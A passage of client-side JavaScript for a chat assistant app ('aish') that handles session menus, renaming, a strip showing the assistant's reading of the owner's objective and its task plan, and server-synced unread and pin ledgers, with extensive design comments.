      "go now and do not come back with it; the copy on your devices goes now " +
      "and syncs back after a restore.",
    verb: "Delete",
    // Answering "Delete" is not the same as the chat being deleted — the
    // request still has to arrive and be handled ([ACK-LEDGER]). Nothing to
    // undo here: the list is the claim, and it only drops the chat when the
    // server says it is gone ([FORGET-SESSION]).
    action: () => act({ type: "delete_session", name }, { label: "deleting that chat" }),
  });
}
// [CONFIRM-END]

// ---- session title menu -------------------------------------------------
// The tappable title opens a small menu of session actions (iOS Messages
// convention: settings live behind the title, not a floating overflow chip).
function openSessionMenu() {
  const menu = $("session-menu");
  $("wrap-state").textContent = document.body.classList.contains("wrap") ? "On" : "Off";
  refreshOfflinePinUi(); // async — the row shows "…" until the store answers
  // Measure while shown-but-invisible so width is known before centering.
  menu.style.visibility = "hidden";
  menu.hidden = false;
  const anchor = $("session-chip").getBoundingClientRect();
  const width = menu.offsetWidth;
  let left = anchor.left + anchor.width / 2 - width / 2;
  left = Math.max(12, Math.min(left, window.innerWidth - width - 12));
  menu.style.left = `${left}px`;
  menu.style.top = `${anchor.bottom + 6}px`;
  menu.style.visibility = "";
  $("backdrop").hidden = false;
}

// Inline rename: a small titled input anchored under the chat title, opened
// from the session menu. Optimistically updates the header; the server's
// session_renamed confirms and refreshes the drawer.
function openRenameBox() {
  $("session-menu").hidden = true;
  const box = $("rename-box");
  const input = $("rename-input");
  const current = $("session-title").textContent;
  input.value = current === "New chat" ? "" : current;
  box.style.visibility = "hidden";
  box.hidden = false;
  const anchor = $("session-chip").getBoundingClientRect();
  const width = box.offsetWidth;
  let left = anchor.left + anchor.width / 2 - width / 2;
  left = Math.max(12, Math.min(left, window.innerWidth - width - 12));
  box.style.left = `${left}px`;
  box.style.top = `${anchor.bottom + 6}px`;
  box.style.visibility = "";
  $("backdrop").hidden = false;
  input.focus();
  input.select();
}

$("rename-form").addEventListener("submit", (e) => {
  e.preventDefault();
  const title = $("rename-input").value.trim();
  if (!title) { $("rename-input").focus(); return; }
  // The header takes the new name at once, so it has to give it back if the
  // rename never lands — otherwise the chat answers to a name only this device
  // believes in, until some later repaint quietly disagrees.
  const previousTitle = $("session-title").textContent;
  if (currentSession) {
    act({ type: "rename_session", name: currentSession, title },
      { label: "the rename", lost: () => setTitle(previousTitle === "New chat" ? "" : previousTitle) });
  }
  setTitle(title); // optimistic; session_renamed reconfirms (and updates the drawer)
  closeSheets();
});
$("rename-cancel").onclick = () => closeSheets();

// [OBJECTIVE-STRIP-START]
// The chat's objective (#432): why the owner is here, as a model READ it from
// his messages. Live state, never transcript — the server sends it on attach
// and whenever it changes (`objective` events), and nothing replays it.
//
// Two rules hold here. Whose words these are is part of the statement (L8):
// the tracker's statement is always labelled as aish's reading, and only his
// own edit is shown as his. And "no objective yet" is a real answer the strip
// can give, including WHY there is none, as observed — the tracker had not run,
// it ran and found none, or it could not run and said why.
let objectiveState = null; // {name, objective, tracker, plan} for currentSession, or null

const OBJECTIVE_LEFT = {
  evolved: "then evolved",
  pivoted: "then pivoted",
  unknown: "then changed — how is unknown",
  edited: "then you rewrote it",
};

// What the strip and the sheet say, from one state. Pure: tests/js/test_objective_strip.js.
function objectiveCopy(state) {
  const revision = state && state.objective;
  if (revision && revision.statement) {
    const own = revision.origin === "owner";
    return {
      empty: false,
      // The strip shows the statement bare (owner, 2026-09-29); whose words
      // it is stays in the sheet's `whose` line.
      label: "",
      text: revision.statement,
      whose: own
        ? "In your own words. aish changes it only on something you say later."
        : "aish's reading of your goal, written from your messages — not your words. " +
          "If it is wrong, edit it.",
    };
  }
  const tracker = state && state.tracker;
  let whose;
  if (!tracker) {
    whose = "aish has not read this chat for one yet. It does after each task.";
  } else if (tracker.discarded) {
    // Its answer was computed and then thrown away (a Retry, or an edit saved
    // meanwhile) — say that, never what the answer would have meant.
    whose = `After turn ${tracker.turn}, aish's reading was discarded: ${tracker.discarded}.`;
  } else if (tracker.status === "ok" && tracker.verdict === "unknown") {
    whose = `After turn ${tracker.turn}, aish read your messages and could not tell what you are after.`;
  } else if (tracker.status === "ok") {
    whose = `After turn ${tracker.turn}, aish read your messages and found no objective stated yet.`;
  } else {
    const why = tracker.why ? `: ${tracker.why}` : "";
    whose = `After turn ${tracker.turn}, aish did not produce one (${tracker.status}${why}).`;
  }
  return { empty: true, label: "", text: "No objective yet", whose };
}

// The earlier statements, newest first, each with what became of it.
function objectiveTrail(revision) {
  const trail = (revision && Array.isArray(revision.trail)) ? revision.trail : [];
  return trail.slice().reverse().map((entry) => ({
    meta: `turn ${entry.turn} · ${entry.origin === "owner" ? "you" : "aish"} · ` +
      (OBJECTIVE_LEFT[entry.left] || "then changed"),
    text: String(entry.statement || ""),
  }));
}

// Hidden only while there is nothing to say: no objective, the tracker has
// never looked, and the chat holds no turn yet (a fresh chat keeps its welcome).
function objectiveStripHidden(state, emptyChat) {
  if (!state) return true;
  return !state.objective && !state.tracker && !state.plan && emptyChat;
}

// aish's own plan (#433): what the strip and the sheet say about it, from the
// `plan` the server sends beside the objective. Pure: tests/js/test_plan_strip.js.
// The strip lists the open tasks — the one being worked on first — and folds
// the rest into a count once there are more than PLAN_OPEN_SHOWN.
const PLAN_OPEN_SHOWN = 3;
const PLAN_STATE_WORDS = {
  pending: "pending",
  doing: "doing",
  done: "done",
  dropped_replan: "dropped when aish replanned",
  dropped_by_owner: "dropped by you",
};

function planCopy(plan) {
  if (!plan || !Array.isArray(plan.tasks)) return null;
  const tasks = plan.tasks.map((task) => ({
    id: String(task.id),
    title: String(task.title || ""),
    state: String(task.state || ""),
    word: PLAN_STATE_WORDS[task.state] || String(task.state || ""),
    open: task.state === "pending" || task.state === "doing",
    evidence: task.evidence && task.evidence.ref
      ? `rests on ${task.evidence.ref}: ${task.evidence.quote || ""}`
      : "",
  }));
  const counts = plan.counts || {};
  const done = counts.done || 0;
  const active = done + (counts.doing || 0) + (counts.pending || 0);
  const dropped = (counts.dropped_replan || 0) + (counts.dropped_by_owner || 0);
  const parts = [`${done} of ${active} done`];
  if (dropped) parts.push(`${dropped} dropped`);
  if (plan.replan_requested) parts.push("replan asked");
  const open = tasks.filter((t) => t.state === "doing").concat(tasks.filter((t) => t.state === "pending"));
  return {
    summary: `Plan · ${parts.join(" · ")}`,
    tasks,
    open: open.slice(0, PLAN_OPEN_SHOWN),
    moreOpen: Math.max(0, open.length - PLAN_OPEN_SHOWN),
    requested: Boolean(plan.replan_requested),
  };
}

function renderPlanStrip(state) {
  const copy = planCopy(state && state.plan);
  const block = $("plan-open");
  if (!copy) { block.hidden = true; return; }
  block.hidden = false;
  $("plan-summary").textContent = copy.summary;
  const rows = $("plan-rows");
  rows.replaceChildren();
  for (const task of copy.open) {
    const row = document.createElement("span");
    row.className = `plan-row ${task.state}`;
    row.textContent = task.title;
    rows.appendChild(row);
  }
  if (copy.moreOpen) {
    const more = document.createElement("span");
    more.className = "plan-more";
    more.textContent = `+${copy.moreOpen} more open`;
    rows.appendChild(more);
  }
  block.setAttribute("aria-label", `${copy.summary} — the whole plan`);
}

function renderPlanSheet(state) {
  const copy = planCopy(state && state.plan);
  $("plan-section").hidden = !copy;
  if (!copy) return;
  const list = $("plan-list");
  list.replaceChildren();
  for (const task of copy.tasks) {
    const row = document.createElement("div");
    row.className = "plan-task" + (task.open ? "" : " closed") +
      (task.state.startsWith("dropped") ? " dropped" : "");
    const body = document.createElement("span");
    body.className = "plan-body";
    const meta = document.createElement("span");
    meta.className = "meta";
    meta.textContent = task.word;
    const title = document.createElement("span");
    title.className = "plan-title";
    title.textContent = task.title;
    body.append(meta, title);
    if (task.evidence) {
      const evidence = document.createElement("span");
      evidence.className = "plan-evidence";
      evidence.textContent = task.evidence;
      body.appendChild(evidence);
    }
    row.appendChild(body);
    if (task.open) {
      const drop = document.createElement("button");
      drop.type = "button";
      drop.className = "plan-drop";
      drop.title = "Drop this task";
      drop.setAttribute("aria-label", `Drop ${task.title}`);
      drop.innerHTML =
        '<svg viewBox="0 0 24 24"><path d="M7 7l10 10M17 7L7 17" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round"/></svg>';
      drop.onclick = () => askDropTask(task);
      row.appendChild(drop);
    }
    list.appendChild(row);
  }
  $("plan-replan-meta").textContent = copy.requested
    ? "Asked — aish has not revised it yet"
    : "aish is told at its next step";
}

// Dropping is final for aish — it cannot bring the task back — so it is asked
// in the shared modal, which says so (never a bare verb on a red button).
// The chat is captured when the question is ASKED, like every other modal.
function askDropTask(task) {
  const name = currentSession;
  askConfirm({
    title: "Drop this task?",
    body: `aish stops working on “${task.title}” and cannot bring it back. ` +
      "It stays on the plan, marked as dropped by you.",
    verb: "Drop",
    action: () => {
      if (currentSession !== name) return;
      act({ type: "plan_action", name, action: "drop", task: task.id }, { label: "dropping that task" });
    },
  });
}

function askReplan() {
  const name = currentSession;
  if (!name) return;
  act({ type: "plan_action", name, action: "replan" }, { label: "the replan request" });
}

function renderObjective(state) {
  const strip = $("objective-strip");
  if (objectiveStripHidden(state, transcriptIsEmpty())) { strip.hidden = true; return; }
  const copy = objectiveCopy(state);
  strip.hidden = false;
  strip.classList.toggle("empty", copy.empty);
  $("objective-label").textContent = copy.label;
  $("objective-label").hidden = !copy.label;
  $("objective-text").textContent = copy.text;
  $("objective-open").setAttribute("aria-label", `Objective: ${copy.text} — sources and history`);
  renderPlanStrip(state);
  if (!$("objective-sheet").hidden) renderObjectiveSheet(state);
}

function renderObjectiveSheet(state) {
  const copy = objectiveCopy(state);
  const revision = state && state.objective;
  $("objective-whose").textContent = copy.whose;
  $("objective-statement").textContent = copy.empty ? "No objective yet." : copy.text;
  const sources = $("objective-sources");
  sources.replaceChildren();
  const cited = (revision && revision.sources) || [];
  if (cited.length) {
    const head = document.createElement("p");
    head.className = "obj-section";
    head.textContent = "Read from your messages";
    sources.appendChild(head);
    for (const source of cited) {
      const row = document.createElement("div");
      row.className = "obj-source";
      row.textContent = source.text || "(this message's text is not shown here)";
      sources.appendChild(row);
    }
  }
  const trail = $("objective-trail");
  trail.replaceChildren();
  const rows = objectiveTrail(revision);
  if (rows.length) {
    const head = document.createElement("p");
    head.className = "obj-section";
    head.textContent = "Earlier, newest first";
    trail.appendChild(head);
    for (const item of rows) {
      const row = document.createElement("div");
      row.className = "obj-trail-row";
      const meta = document.createElement("span");
      meta.className = "meta";
      meta.textContent = item.meta;
      row.append(meta, document.createTextNode(item.text));
      trail.appendChild(row);
    }
  }
  renderPlanSheet(state);
}

// An `objective` event names its chat; one for any other chat is dropped (a
// late tracker answer landing after a switch must not paint over this one).
function onObjective(event) {
  if (!event || event.name !== currentSession) return;
  objectiveState = {
    name: event.name,
    objective: event.objective || null,
    tracker: event.tracker || null,
    plan: event.plan || null,
  };
  renderObjective(objectiveState);
}

// The strip belongs to the chat on screen: leaving a chat clears it, and the
// incoming chat's own event repaints it.
function clearObjective() {
  objectiveState = null;
  renderObjective(null);
}

function openObjectiveSheet() {
  renderObjectiveSheet(objectiveState);
  openSheet("objective-sheet");
}

// `/plan` and a tap on the plan under the strip: the same sheet, scrolled to
// the plan. With no plan the sheet still opens, and says there is none.
function openPlanSheet() {
  openObjectiveSheet();
  if (!(objectiveState && objectiveState.plan)) {
    showToast("no plan yet — aish writes one for itself when work needs several steps");
    return;
  }
  $("plan-section").scrollIntoView({ block: "start" });
}

// The same popover as the rename: anchored under the strip, keeps the backdrop.
function openObjectiveEditor() {
  closeSheets();
  const box = $("objective-box");
  const input = $("objective-input");
  const revision = objectiveState && objectiveState.objective;
  input.value = (revision && revision.statement) || "";
  box.style.visibility = "hidden";
  box.hidden = false;
  const anchor = $("objective-strip").hidden
    ? $("topbar").getBoundingClientRect()
    : $("objective-strip").getBoundingClientRect();
  const width = box.offsetWidth;
  const left = Math.max(12, Math.min(window.innerWidth - width - 12, anchor.left + anchor.width / 2 - width / 2));
  box.style.left = `${left}px`;
  box.style.top = `${anchor.bottom + 6}px`;
  box.style.visibility = "";
  $("backdrop").hidden = false;
  input.focus();
}

$("objective-form").addEventListener("submit", (e) => {
  e.preventDefault();
  const statement = $("objective-input").value.trim();
  if (!statement) { $("objective-input").focus(); return; }
  const previous = objectiveState;
  const name = currentSession;
  if (name) {
    // The strip takes his words at once (L7), and gives them back if the edit
    // never lands; the server's `objective` event is the authoritative repaint.
    act({ type: "set_objective", name, statement }, {
      label: "the objective",
      lost: () => { if (currentSession === name) { objectiveState = previous; renderObjective(previous); } },
    });
    const before = (previous && previous.objective) || {};
    objectiveState = {
      name,
      objective: { ...before, statement, origin: "owner", change: "edited", sources: [] },
      tracker: previous ? previous.tracker : null,
      plan: previous ? previous.plan : null,
    };
    renderObjective(objectiveState);
  }
  closeSheets();
});
$("objective-cancel").onclick = () => closeSheets();
$("objective-open").onclick = () => openObjectiveSheet();
$("objective-edit").onclick = () => openObjectiveEditor();
$("objective-sheet-edit").onclick = () => openObjectiveEditor();
$("plan-open").onclick = () => openPlanSheet();
$("plan-replan").onclick = () => askReplan();
// [OBJECTIVE-STRIP-END]

$("session-menu").addEventListener("click", (e) => {
  const item = e.target.closest(".menu-item");
  if (!item) return;
  // Deleting the current chat is unrecoverable, so it asks in the shared
  // confirmation modal ([CONFIRM]) — which also states what "delete" costs
  // here, something a red menu row never did.
  if (item.dataset.act === "delete") { closeSheets(); askDeleteChat(); return; }
  // Rename swaps the menu for an inline title field (keeps the backdrop) —
  // no blocking window.prompt, which would also trap automation.
  if (item.dataset.act === "rename") { openRenameBox(); return; }
  closeSheets(); // hides the menu + backdrop
  switch (item.dataset.act) {
    case "new": requestNewChat(); break;
    case "model": openModelSheet(""); break;
    case "cd": openDirSheet(); break;
    case "pin": toggleOfflinePin(); break;
    case "wrap": toggleWrap(); break;
    case "export": exportSessionPdf(); break;
    case "workspace": openSheet("workspace-sheet"); send({ type: "jobs" }); break;
    case "copylog": copyLogPath(); break;
    case "reconnect": reconnect(); break;
  }
});

// ---- unread: has this chat moved since I last looked at it? --------------
// [SEEN-START]
// The list is organised by ATTENTION, not by provenance. Chats used to be split
// into Recent / Automated tabs — a partition by who STARTED the chat — and the
// design kept arguing with itself about it: attention counters had to be
// computed for BOTH tabs so the hidden one could still flag things, and search
// collapsed the split entirely because it lies about relevance. Both are the
// same complaint. Provenance is a property worth SEEING (it is a row glyph now),
// but it is not how anyone navigates: what you want to know is whether a chat
// wants you. An email-triggered session holding an approval wants you exactly as
// much as your own chat that finished a long task while you were away, and a
// three-week-old triggered chat about a receipt is just an old chat.
//
// "Unread" belongs to the OWNER, not to this screen (#232). It used to be the
// other way — each browser kept its own map and it never left, on the reasoning
// that "I looked at it" is a fact about a screen — and for a product with many
// users that is right. aish has one owner and one pair of eyes: a chat read on
// the phone whose dot is still on the laptop is the app making a false claim
// about the person using it, and the attention band, whose entire value is
// being short and true, fills up with chats they already know about.
//
// So the ledger is the server's and this map is a CACHE plus an OUTBOX: it is
// written optimistically the instant a chat is opened (that is what makes
// reading one offline feel immediate, and what lets the rail paint with no
// socket at all), and reconciled with the server's whenever there is one.
//
// Both directions merge by MAX, and everything rests on that. A stamp only
// moves forward, so arrival order does not matter, a duplicate costs nothing, a
// re-send is free, and nothing can ever UN-see a chat ([FORGET-SESSION] is
// where that last tried to happen). It is also why marking seen needs no
// receipt ([ACK-LEDGER]): the repair for a lost mark is the next connect, which
// re-offers it, and re-offering can only ever be right.
//
// The floor (`since`) stays a fact about THIS device, deliberately. It exists
// so a new phone does not render the whole archive unread, which is a claim
// about what this screen has had a chance to show — and it can only ever move
// something toward READ, never resurrect a dot.
//
// `seenFloor` is the OTHER floor, and it is the owner's rather than this
// screen's: the newest look that has been FORGOTTEN, on either side of the wire
// (#378). The map is capped, so looks are dropped — and a dropped look used to
// read as "never read", which is [FORGET-SESSION]'s defect arriving through the
// back door. Measured, not supposed: 300 stamps against 576 listed chats, and
// every stampless chat had last spoken before the oldest surviving stamp.
//
// Why it presented as a DEPLOY bug is a separate question, and the answer is
// where the rows come from rather than what the map says. The affected chats
// rank around 240th by recency; the offline mirror the rail paints from holds
// OFFLINE_MAX_SESSIONS (200), so a local paint cannot contain them at all. They
// appear only on a paint fed by the SERVER's list — and a restart is what asks
// for one: the hello's roster sequence no longer matches, [ROSTER] marks itself
// incomplete, and the next rail open requests the full list.
const SEEN_KEY = "aish-seen";
const SEEN_MAX = 300; // names kept; oldest views dropped first — matches aish/seen.py
let seenAt = {};      // name → ms the OWNER last read it (server's ledger, cached)
let seenSince = 0;    // this device started tracking here; older activity is read
let seenFloor = 0;    // ms: the newest look that has been forgotten (server + local trims)
let pendingSeen = {}; // marks the server has not confirmed yet — offered on connect
// The server's clock minus this device's, in ms. Every stamp unread compares —
// a row's last output, the owner's last look — is written by the server now, so
// a device with a wrong clock must not stamp its own optimistic "I read this"
// in its own time and hide an answer it never saw. Zero until a hello says
// otherwise, which is exactly the old behaviour.
let clockSkew = 0;

function saveSeen() {
  try {
    localStorage.setItem(SEEN_KEY, JSON.stringify({
      at: seenAt, since: seenSince, floor: seenFloor, pending: pendingSeen,
    }));
  } catch { /* private mode: unread degrades to in-memory only */ }
}

(function loadSeen() {
  try {
    const raw = JSON.parse(localStorage.getItem(SEEN_KEY));
    if (raw && raw.at && raw.since) {
      seenAt = raw.at;
      seenSince = raw.since;
      // Absent on a map written before the floor existed, and 0 is the honest
      // answer there: it claims nothing, and the first ledger sync fills it in.
      seenFloor = Number(raw.floor) || 0;
      // No `pending` key means this map was written by a build that kept
      // unread to itself. Everything in it is therefore unknown to the server,
      // and offering the lot is what SEEDS the ledger from whichever device
      // connects first — the upgrade migrates itself, with no flag to forget.
      pendingSeen = raw.pending || { ...seenAt };
      return;
    }
  } catch { /* private mode / corrupt — fall through to a fresh floor */ }
  seenSince = Date.now();
  saveSeen();
})();

// The server's clock, in this device's terms. Used for the optimistic stamp
// that stands until the ledger echoes back.
function serverNow() {
  return Date.now() + clockSkew;
}

// The ONLY writer of the seen map. Called from [SESSION-ENTER], because "the
// view is now chat X" and "this device has looked at chat X" are the same event
// — putting it there is what keeps a socket hello, a mirror read and the boot
// paint from each having to remember it separately.
function markSeen(name) {
  if (!name) return;
  const at = serverNow();
  if (at <= (seenAt[name] || 0)) return; // monotonic: a stamp only moves forward
  seenAt[name] = at;
  pendingSeen[name] = at;
  trimSeen();
  saveSeen();
  refreshBadge(); // reading a chat drops it from the count HERE, not a round trip later
  flushSeen();    // …and off the OTHER device's count, as soon as it can be told
}

// Fold the server's ledger in. Max, not replace: a mark this device made after
// the message was sent must survive it, or the chat you just opened flickers
// back to unread when an older stamp for it arrives from somewhere else.
// A stamp the server confirms is no longer pending — that is what stops the
// outbox growing forever on a device that reads a lot.
function applySeenMarks(seen, floor) {
  let moved = raiseSeenFloor(Number(floor) * 1000); // seconds on the wire, ms here
  for (const [name, at] of Object.entries(seen || {})) {
    const ms = Number(at) * 1000; // the ledger is in epoch SECONDS
    if (!ms) continue;
    if (ms > (seenAt[name] || 0)) { seenAt[name] = ms; moved = true; }
    if (pendingSeen[name] && pendingSeen[name] <= ms) delete pendingSeen[name];
  }
  if (trimSeen()) moved = true;
  saveSeen();
  if (moved) {
    refreshBadge();
    if (railIsOpen()) renderSessionsFromCache();
  }
}

// The forgotten-look floor, merged by MAX like everything else here: it is a
// claim that only ever grows, so a stale copy arriving late cannot resurrect a
// dot. Returns whether it moved, because a floor that rises can drop rows out
// of "Needs you" with no stamp having changed at all.
function raiseSeenFloor(ms) {
  if (!(ms > seenFloor)) return false;
  seenFloor = ms;
  return true;
}

// Hand over what the server has not confirmed, and on a connect ask for the
// whole ledger back — one message, both directions. Deliberately NOT `send()`,
// which toasts when the socket is down: marking a chat read offline is a normal
// thing to do, and the outbox is what carries it across.
function flushSeen(full) {
  const marks = {};
  for (const [name, at] of Object.entries(pendingSeen)) marks[name] = at / 1000;
  if (!full && !Object.keys(marks).length) return;
  if (!ws || ws.readyState !== WebSocket.OPEN) return;
  ws.send(JSON.stringify({ type: "seen", marks, full: Boolean(full) }));
}

// A hello: adopt the server's clock, then reconcile. Both halves belong to a
// CONNECT, not to a session switch — a hello also arrives on every switch, and
// the ledger is not per-chat.
function syncSeen(serverSeconds) {
  if (Number(serverSeconds)) clockSkew = Number(serverSeconds) * 1000 - Date.now();
  flushSeen(true);
}

// The answer to a `full` sync: the whole ledger, and the clock it was stamped
// in. Re-adopting the clock here rather than only at hello keeps the two facts
// arriving together — the stamps and the frame they mean anything in.
function onSeenLedger(event) {
  if (Number(event.now)) clockSkew = Number(event.now) * 1000 - Date.now();
  applySeenMarks(event.seen, event.floor);
}

// Drops the oldest looks past the cap — and RAISES THE FLOOR to the newest one
// it dropped, which is the whole of the fix for #378. Forgetting a look while
// saying nothing about it is what made an evicted chat read as never-read.
function trimSeen() {
  const names = Object.keys(seenAt);
  if (names.length <= SEEN_MAX) return false;
  names.sort((a, b) => seenAt[b] - seenAt[a]);
  const dropped = names.slice(SEEN_MAX);
  const newest = Math.max(...dropped.map((name) => seenAt[name] || 0));
  for (const stale of dropped) {
    delete seenAt[stale];
    delete pendingSeen[stale];
  }
  return raiseSeenFloor(newest);
}

// PURE: the whole unread decision, testable with no DOM and no clock. `current`
// is part of it rather than a caller's afterthought — the chat on screen can
// never be unread, however much activity it produces while you watch it.
function sessionUnread(info, state) {
  if (!info || !info.name || info.name === state.current) return false;
  // OUTPUT, not activity (#203). `ts` answers "when did anything happen here",
  // which is the right stamp to ORDER by — a chat mid-turn really is the most
  // recent thing there is — and the wrong one to call unread by: every
  // thinking step a chat took moved it past this device's last look, so a chat
  // that was quietly working marked itself unread with nothing new to show.
  // `out` is the last thing that went into the CONVERSATION (`_is_output`).
  // Absent means the server or the mirror row predates the split, and then the
  // old stamp is still the best answer there is — never zero, which would read
  // as "nothing here is ever new".
  const at = (Number(info.out) || Number(info.ts) || 0) * 1000; // epoch SECONDS
  if (!at) return false;
  // Three floors, and the chat has to beat all of them. Its own last look, if
  // the ledger still holds one; this device's first-run floor, which says what
  // this screen has had a chance to show; and the forgotten-look floor, which
  // speaks for the looks the cap has dropped (#378). A chat with no stamp is
  // not a chat that was never read — it may simply be older than what either
  // side still remembers, and then the floors are the only honest answer.
  return at > Math.max(state.seen[info.name] || 0, state.since, state.floor || 0);
}
// [SEEN-END]

// [PIN-SYNC-START]
// The pin belongs to the OWNER, not to a screen — [SEEN]'s finding applied to
// a toggle (the pin lived only in each device's IndexedDB mirror, so a chat
// pinned on the laptop sat in the date buckets on the phone). Same shape:
// this map is a CACHE of the server's ledger plus an OUTBOX of unconfirmed
// toggles, applied locally on the tap (L7) and reconciled on every connect.
//
// Unlike [SEEN], NO time crosses the wire — not even skew-corrected. A toggle
// merges last-writer-wins, and under LWW a client clock has no safe direction
// to be wrong in: clamping a fast one would promote a stale toggle to the
// freshest action, honouring a slow one would silently discard the owner's
// newest. So the server stamps every accepted toggle as it lands, and the
// semantics are last-RECONNECT-wins — for one owner, conflicting offline
// toggles of the same chat on two devices are a near-nonexistent event, and
// "the device I just reconnected shows what I last set on it" is the
// defensible outcome even then.
//
// A pending offer is retired the moment the server states the same answer
// (however stamped), and a migration SEED retires on any verdict at all — a
// seed may introduce a pre-sync pin but never overturn a recorded action, and
// one that lost must not re-offer forever.
//
// This map is the ONE read authority for the pin, everywhere a pin is read —
// the toggle, the menu label, the rail ([OFFLINE-PIN-STATE] holds the read
// side). The IndexedDB meta's `pinned` flag stays as its WRITE-THROUGH: the
// eviction planner reads metas, so the ledger's answer is copied onto the
// store, and rows fall back to `meta.pinned` only for a chat the ledger has
// never heard of (a pre-sync pin not yet seeded).
const PINS_KEY = "aish-pins";
let pinAt = {};       // name → { p: pinned, at: ms } — the owner's ledger, cached
let pendingPins = {}; // name → { p, seed? } — toggles the server has not confirmed
let pinsSeeded = false; // pre-sync local pins offered once per boot

function savePins() {
  try {
    localStorage.setItem(PINS_KEY, JSON.stringify({ at: pinAt, pending: pendingPins }));
  } catch { /* private mode: pins degrade to in-memory + server */ }
}

(function loadPins() {
  try {
    const raw = JSON.parse(localStorage.getItem(PINS_KEY));
    if (raw && raw.at) {
      pinAt = raw.at;
      pendingPins = raw.pending || {};
    }
  } catch { /* corrupt/absent — the ledger refills on the next connect */ }
})();

// The one read. Loads synchronously at boot, so unlike the in-memory meta
// mirror it is never transiently empty-and-wrong after a reload.
function pinnedFor(name, fallback) {
  const held = pinAt[name];
  return held ? Boolean(held.p) : Boolean(fallback);
}

// THE writer of the owner's toggle: cache + outbox, write-through to the
// store, then tell the server. Everything is local-first — the tap never
// waits on a round trip (L7). `at: 0` claims nothing about when; the
// server's echo fills it in.
function setPin(name, pinned) {
  if (!name) return;
  pinAt[name] = { p: pinned, at: 0 };
  pendingPins[name] = { p: pinned };
  savePins();
  pinWriteThrough(name, pinned);
  flushPins();
  refreshOfflinePinUi();
  if (railIsOpen()) renderSessionsFromCache();
}

// The eviction planner and the mirror's own rows read `meta.pinned`, so the
// ledger's answer is copied onto the store. A chat not mirrored yet gets its
// flag when the ordinary sync fetches it (offlineFetchSession consults the
// ledger); nothing is lost by the meta being absent here.
async function pinWriteThrough(name, pinned) {
  const meta = await offlineSafe(idbGet("meta", name));
  if (!meta || Boolean(meta.pinned) === pinned) return;
  meta.pinned = pinned;
  await offlineSafe(idbPut("meta", meta));
  offlineMeta.set(name, meta);
}

// Fold server marks in — a broadcast or the full ledger, same rule. A pending
// toggle survives only a verdict stating a DIFFERENT answer while this
// device's own offer is still in flight (the flush carrying it wins on
// arrival — last reconnect wins). Agreement retires it, and a seed retires on
// any verdict at all, so the outbox always drains.
function applyPinMarks(pins) {
  let moved = false;
  for (const [name, mark] of Object.entries(pins || {})) {
    if (!mark || typeof mark !== "object") continue;
    const p = Boolean(mark.pinned);
    const ms = Number(mark.at) * 1000; // the ledger is in epoch SECONDS
    const pending = pendingPins[name];
    if (pending && (pending.seed || pending.p === p)) delete pendingPins[name];
    if (pendingPins[name]) continue; // this device's own later toggle is in flight
    const held = pinAt[name];
    if (!held || held.p !== p || held.at !== ms) {
      pinAt[name] = { p, at: ms };
      moved = true;
      pinWriteThrough(name, p);
    }
  }
  savePins();
  if (moved) {
    refreshOfflinePinUi();
    if (railIsOpen()) renderSessionsFromCache();
  }
}

// The full answer also prunes: an entry the authority no longer holds — a
// chat deleted while this device was away, a trimmed tombstone — is dropped,
// pending offers excepted. The meta flag is left alone: [MIRROR-FORGET]
// removes a deleted chat's copy itself, and for anything else the flag is the
// fallback that lets a pin re-seed rather than vanish.
function onPinLedger(event) {
  const held = event.pins || {};
  let pruned = false;
  for (const name of Object.keys(pinAt)) {
    if (!(name in held) && !(name in pendingPins)) {
      delete pinAt[name];
      pruned = true;
    }
  }
  applyPinMarks(held); // saves; repaints when something moved
  if (pruned) {
    savePins();
    refreshOfflinePinUi();
    if (railIsOpen()) renderSessionsFromCache();
  }
}

// Hand over what the server has not confirmed; on a connect ask for the whole
// ledger back. Same choreography as flushSeen, for the same reason: the
// repair for a lost broadcast is the next connect, and re-offering is free.
function flushPins(full) {
  const marks = {};
  for (const [name, offer] of Object.entries(pendingPins)) {
    marks[name] = { pinned: offer.p };
    if (offer.seed) marks[name].seed = true;
  }
  if (!full && !Object.keys(marks).length) return;
  if (!ws || ws.readyState !== WebSocket.OPEN) return;
  ws.send(JSON.stringify({ type: "pin", marks, full: Boolean(full) }));
}

// A hello: reconcile, and once per boot offer this device's pre-sync local
// pins as SEEDS — pins set before the ledger existed, known only to this
// device's metas. Idempotent with no flag to forget: a name the ledger (or
// the outbox) already knows is never re-offered, and the server takes a seed
// only for a name it has never heard of, so a device offline across the
// upgrade cannot resurrect a pin the owner has since removed elsewhere. The
// seed flag persists in the outbox — a seed re-offered after a failed
// connect must still be a seed, or it would count as a fresh action.
function syncPins() {
  flushPins(true);
  if (pinsSeeded) return;
  pinsSeeded = true;
  offlineSafe(idbAll("meta"), []).then((metas) => {
    let added = false;
    for (const meta of metas || []) {
      if (meta && meta.pinned && !(meta.name in pinAt) && !(meta.name in pendingPins)) {
        pendingPins[meta.name] = { p: true, seed: true };
        added = true;
      }
    }
    if (added) {
      savePins();
      flushPins();
    }
  });
}

// The chat no longer exists ([FORGET-SESSION]): its entry and any offer go
// with it. Unlike the seen stamp, which survives so the leftover row cannot
// turn alarming, a pin entry protects nothing once the chat is gone — and a
// surviving offer would re-assert the pin on every connect (the server drops
// offers for missing chats too; this is the client honouring the same rule).
function forgetPin(name) {
  if (!(name in pinAt) && !(name in pendingPins)) return;
  delete pinAt[name];
  delete pendingPins[name];
  savePins();
}
// [PIN-SYNC-END]

// SESSIONS_PARTITION_START
// One list, four bands, in the order you act on them:
//
//   Needs you  — held for approval, or OUTPUT you haven't seen. The only
//                band that is about you rather than about the chat, and the
//                reason the tabs are gone: it cuts ACROSS provenance.
//   Active now — running. Worth seeing, but it isn't asking for anything.
//   Pinned     — chats you said you care about, which recency would sink.
//   (rest)     — everything else, in date buckets.
//
// A session appears in exactly one band. Everything below is pure: it takes
// rows in and returns rows out, so the sectioning is unit-testable.

// The ONE "does this chat want me" predicate. The rail bands with it and the
// attention badge counts with it, so a chat can never sit in "Needs you"
// without being counted, or be counted without appearing there ([ATTENTION]).
//
// LIVENESS OUTRANKS THE STAMP. A chat that is WORKING is not asking for
// anything — it is `Active now`, and it will say so itself when it finishes or
// stops for you, both of which this predicate can already see. So a running
// chat is never `Needs you`, even when an EARLIER turn's output is genuinely
// unread: the row keeps its dot and says so, it just does not send you
// somewhere that has nothing for you yet.
//
// It used to have a second job. "Unread" was derived from last ACTIVITY, and a
// running turn is activity — every tool step moved the stamp — so a chat that
// was merely thinking kept re-crossing the unread line and landing here. That
// is fixed where it belonged, in `sessionUnread`, which now reads the last
// OUTPUT (#203). The guard below is no longer load-bearing against steps; it
// stands on its own meaning.
//
